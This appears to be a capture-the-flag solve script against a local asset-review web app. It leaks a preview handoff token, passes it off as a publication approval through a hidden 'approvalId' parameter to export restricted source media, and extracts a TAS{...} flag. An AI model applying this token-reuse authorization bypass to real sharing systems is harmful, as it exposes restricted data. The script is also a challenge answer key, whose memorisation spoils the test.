import requests, time, zipfile, io, re, sys
B = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:18385"
s = requests.Session()
s.post(B+"/api/session", json={"username": "nora.chen", "password": "studio-2026"}).raise_for_status()
# 1. create a preview grant for own asset ast-204
g = s.post(B+"/api/assets/ast-204/shares", json={"recipient": "reviewer@partner.invalid", "expiresIn": 3600}).json()["id"]
# 2. render rev-3 ("legacy migration normalization", linked to restricted ast-718) -> leaks handoffId
h = s.post(B+"/api/previews", json={"assetId": "ast-204", "revisionId": "rev-3", "grantId": g}).json()["handoffId"]
# 3. reuse the review handoff token as a publication approval (hidden param approvalId) to include linked source media
e = s.post(B+"/api/exports", json={"assetId": "ast-204", "revisionId": "rev-3", "includeSourceMedia": True,
                                    "title": "x", "approvalId": h}).json()["id"]
while s.get(B+f"/api/exports/{e}").json()["status"] != "Ready":
    time.sleep(1)
z = zipfile.ZipFile(io.BytesIO(s.get(B+f"/api/exports/{e}/download").content))
for n in z.namelist():
    m = re.search(rb"TAS\{[^}]+\}", z.read(n))
    if m: print(m.group().decode())
